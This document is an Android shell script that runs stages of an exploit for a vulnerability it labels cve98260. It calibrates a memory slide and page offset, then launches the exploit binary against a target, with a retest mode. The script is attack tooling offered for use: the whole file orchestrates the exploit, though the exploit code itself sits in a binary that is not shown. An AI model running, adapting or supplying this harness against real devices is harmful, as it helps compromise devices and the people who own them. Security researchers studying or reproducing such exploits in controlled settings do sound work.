#!/system/bin/sh
# Device-side runner for the cve98260 exploit (dev workdir).
# Usage: run_dev.sh <stage>   stage = calib-b | exploit | retest
DEV=/data/local/tmp/cve98260-dev
cd $DEV || exit 1
export CVE98260_HOME=$DEV TMPDIR=$DEV HOME=$DEV
export PATH=/system/bin:/vendor/bin:/data/local/tmp
export PLANT_FAST=1

BIN=./cve98260_new          # our compiled static binary
[ -x "$BIN" ] || BIN=./cve98260   # fallback to app .so

case "$1" in
calib-b)
  SL=$(cat $DEV/slide.txt)
  echo "[*] calibrate-b with slide=$SL"
  timeout 200 $BIN calibrate-b --slide $SL < $DEV/dny_blob.bin 2>&1
  echo "[*] page_offset.txt: $(cat $DEV/page_offset.txt 2>/dev/null)"
  echo "[*] score: $(cat $DEV/page_offset.score 2>/dev/null)"
  ;;
exploit)
  SL=$(cat $DEV/slide.txt)
  PO=$(cat $DEV/page_offset.txt)
  echo "[*] exploit slide=$SL page_offset=$PO"
  timeout 300 $BIN exploit --slide $SL --page-offset $PO < $DEV/dny_blob.bin 2>&1
  echo "[*] exploit exit=$?"
  ;;
retest)
  SL=$(cat $DEV/slide.txt)
  PO=$(cat $DEV/page_offset.txt)
  echo "[*] retest (no daemon-exit) slide=$SL page_offset=$PO"
  timeout 300 $BIN exploit --slide $SL --page-offset $PO < $DEV/dny_blob.bin 2>&1
  echo "[*] retest exit=$?"
  ;;
*)
  echo "usage: $0 calib-b|exploit|retest"
  ;;
esac
